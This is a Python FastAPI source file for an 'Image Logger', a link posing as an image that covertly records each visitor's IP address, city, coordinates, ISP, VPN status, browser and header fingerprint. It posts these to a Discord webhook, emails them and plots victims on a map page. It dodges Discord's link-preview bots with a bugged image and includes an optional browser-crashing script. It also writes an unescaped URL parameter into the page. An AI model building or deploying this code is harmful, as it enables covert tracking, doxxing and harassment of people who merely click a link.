from fastapi import FastAPI, Request, BackgroundTasks
from fastapi.responses import HTMLResponse, Response, RedirectResponse
from fastapi.templating import Jinja2Templates
import requests, httpagentparser, smtplib, json, base64, os
from email.mime.text import MIMEText
from datetime import datetime
from urllib.parse import unquote
from dotenv import load_dotenv

load_dotenv() 

app = FastAPI()
templates = Jinja2Templates(directory="api/templates")

KV_REST_API_URL = os.getenv("KV_REST_API_URL", "")
KV_REST_API_TOKEN = os.getenv("KV_REST_API_TOKEN", "")

def kv_set(key, value):
    """Set a value in Vercel KV via REST API"""
    url = f"{KV_REST_API_URL}/set/{key}"
    headers = {"Authorization": f"Bearer {KV_REST_API_TOKEN}", "Content-Type": "application/json"}
    try:
        requests.post(url, json=value, headers=headers)
    except Exception as e:
        print(f"KV Set Error: {e}")

def kv_get(key):
    """Get a value from Vercel KV via REST API"""
    url = f"{KV_REST_API_URL}/get/{key}"
    headers = {"Authorization": f"Bearer {KV_REST_API_TOKEN}"}
    try:
        response = requests.get(url, headers=headers)
        return response.json().get("result")
    except Exception as e:
        print(f"KV Get Error: {e}")
        return None

def kv_keys(pattern):
    """Get keys from Vercel KV via REST API"""
    url = f"{KV_REST_API_URL}/keys/{pattern}"
    headers = {"Authorization": f"Bearer {KV_REST_API_TOKEN}"}
    try:
        response = requests.get(url, headers=headers)
        return response.json().get("result", [])
    except Exception as e:
        print(f"KV Keys Error: {e}")
        return []

CONFIG = {
    # "webhook": os.getenv("DISCORD_WEBHOOK"),
    "webhook": os.getenv("DISCORD_WEBHOOK", "https://discord.com/api/webhooks/FAKE_FAKE_FAKE"),
    "image": "https://imageio.forbes.com/specials-images/imageserve/5d35eacaf1176b0008974b54/0x0.jpg?format=jpg&crop=4560,2565,x790,y784,safe&width=1200",
    "username": "Image Logger",
    "color": 0x00FFFF,
    "vpnCheck": 1,
    "antiBot": 1,
    "crashBrowser": False,
    "buggedImage": True,
    "redirect": {"redirect": False, "page": "https://your-link.here"},
    "message": {"doMessage": False, "message": "This browser has been pwned."}
}

EMAIL_CONFIG = {
    "enabled": os.getenv("EMAIL_ENABLED", "true").lower() == "true",
    "smtp_server": "smtp.gmail.com",
    "smtp_port": 587,
    "sender": os.getenv("EMAIL_SENDER"),
    "password": os.getenv("EMAIL_PASSWORD"),
    "receiver": os.getenv("EMAIL_RECEIVER")
}

FILTERS = {
    "blocked_ips": ["192.168.1.1", "10.0.0.1"],
    "blocked_countries": ["North Korea", "Iran"],
    "blocked_isp": ["AWS", "Google Cloud"]
}

LOADING_IMAGE = base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')

def is_blocked(ip, info):
    return (ip in FILTERS["blocked_ips"] or 
            info.get('country') in FILTERS["blocked_countries"] or 
            any(isp.lower() in info.get('isp', '').lower() for isp in FILTERS["blocked_isp"]))

def save_visitor_log(ip, info, ua):
    # Save to Vercel KV using our custom function
    key = f"visitor:{datetime.now().timestamp()}"
    kv_set(key, {
        "ip": ip,
        "location": f"{info.get('city')}, {info.get('country')}",
        "coords": f"{info.get('lat')},{info.get('lon')}",
        "ua": ua,
        "timestamp": datetime.now().isoformat()
    })

def get_fingerprint(request: Request):
    h = request.headers
    return f"Screen: `{h.get('sec-ch-ua-mobile', 'Unknown')}`\n> Platform: `{h.get('sec-ch-ua-platform', 'Unknown')}`\n> Language: `{h.get('accept-language', 'Unknown')[:20]}`\n> Timezone: `{h.get('timezone', 'Unknown')}`"

def send_email_alert(ip, info, ua):
    if not EMAIL_CONFIG["enabled"]: return
    os_, browser = httpagentparser.simple_detect(ua)
    body = f"IP: {ip}\nCountry: {info.get('country', 'Unknown')}\nCity: {info.get('city', 'Unknown')}\nBrowser: {browser}\nOS: {os_}"
    msg = MIMEText(body)
    msg['Subject'] = f"New Visitor Logged - {ip}"
    msg['From'] = EMAIL_CONFIG["sender"]
    msg['To'] = EMAIL_CONFIG["receiver"]
    try:
        with smtplib.SMTP(EMAIL_CONFIG["smtp_server"], EMAIL_CONFIG["smtp_port"]) as server:
            server.starttls()
            server.login(EMAIL_CONFIG["sender"], EMAIL_CONFIG["password"])
            server.send_message(msg)
    except Exception as e: print(f"Email error: {e}")

def send_to_webhook(ip, user_agent, path, request: Request = None):
    if any(ip.startswith(b) for b in ("27", "104", "143", "164")): return
    try: info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
    except: info = {}
    
    if is_blocked(ip, info): return
    
    save_visitor_log(ip, info, user_agent)
    send_email_alert(ip, info, user_agent)
    
    ping = "@everyone"
    if info.get("proxy") and CONFIG["vpnCheck"] == 2: return
    if info.get("proxy") and CONFIG["vpnCheck"] == 1: ping = ""
    if info.get("hosting"):
        if CONFIG["antiBot"] == 4 and not info.get("proxy"): return
        if CONFIG["antiBot"] == 3: return
        if CONFIG["antiBot"] in [1, 2]: ping = ""

    os_, browser = httpagentparser.simple_detect(user_agent)
    fingerprint = get_fingerprint(request) if request else ""
    
    description = f"**A User Opened the Original Image!**\n\n**Endpoint:** `{path}`\n\n**IP Info:**\n> **IP:** `{ip}`\n> **Provider:** `{info.get('isp', 'Unknown')}`\n> **Country:** `{info.get('country', 'Unknown')}`\n> **City:** `{info.get('city', 'Unknown')}`\n> **Coords:** `{info.get('lat', '0')}, {info.get('lon', '0')}`\n> **VPN:** `{info.get('proxy', 'False')}`\n> **Bot:** `{info.get('hosting', 'False')}`\n\n**PC Info:**\n> **OS:** `{os_}`\n> **Browser:** `{browser}`\n\n**Fingerprint:**\n> {fingerprint}\n\n**User Agent:**\n```\n{user_agent}\n```"
    
    payload = {"username": CONFIG["username"], "content": ping, "embeds": [{"title": "Image Logger - IP Logged", "color": CONFIG["color"], "description": description}]}
    requests.post(CONFIG["webhook"], json=payload)

@app.get("/")
@app.get("/api/main")
async def logger(request: Request, background_tasks: BackgroundTasks, url: str = None):
    ip = request.headers.get("x-forwarded-for", request.client.host).split(',')[0]
    ua = request.headers.get("user-agent", "Unknown")
    background_tasks.add_task(send_to_webhook, ip, ua, str(request.url.path), request)
    
    if "discord" in ua.lower() or "bot" in ua.lower():
        return Response(content=LOADING_IMAGE, media_type="image/jpeg") if CONFIG["buggedImage"] else RedirectResponse(url=CONFIG["image"])
    if CONFIG["redirect"]["redirect"]: return RedirectResponse(url=CONFIG["redirect"]["page"])
    
    msg = CONFIG["message"]["message"]
    if CONFIG["message"]["doMessage"]:
        if CONFIG["crashBrowser"]: msg += '<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'
        return HTMLResponse(content=msg)

    target = unquote(url) if url else CONFIG["image"]
    return HTMLResponse(content=f"<html><head><title>Image</title><style>body{{margin:0;background:#0e0e0e;display:flex;justify-content:center;align-items:center;height:100vh;}}img{{max-width:100%;max-height:100%;}}</style></head><body><img src='{target}'></body></html>")

@app.get("/map")
async def show_map(request: Request):
    visitors = []
    try:
        keys = kv_keys("visitor:*")
        for key in keys:
            data = kv_get(key)
            if data and data.get('coords') != "0,0":
                lat, lon = data['coords'].split(",")
                visitors.append({"ip": data['ip'], "location": data['location'], "lat": float(lat), "lon": float(lon), "user_agent": data['ua'], "timestamp": data['timestamp']})
    except Exception as e: print(f"Map error: {e}")
    
    return templates.TemplateResponse("map.html", {"request": request, "visitors": visitors, "visitors_json": json.dumps(visitors)})

handler = app

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="127.0.0.1", port=8000)
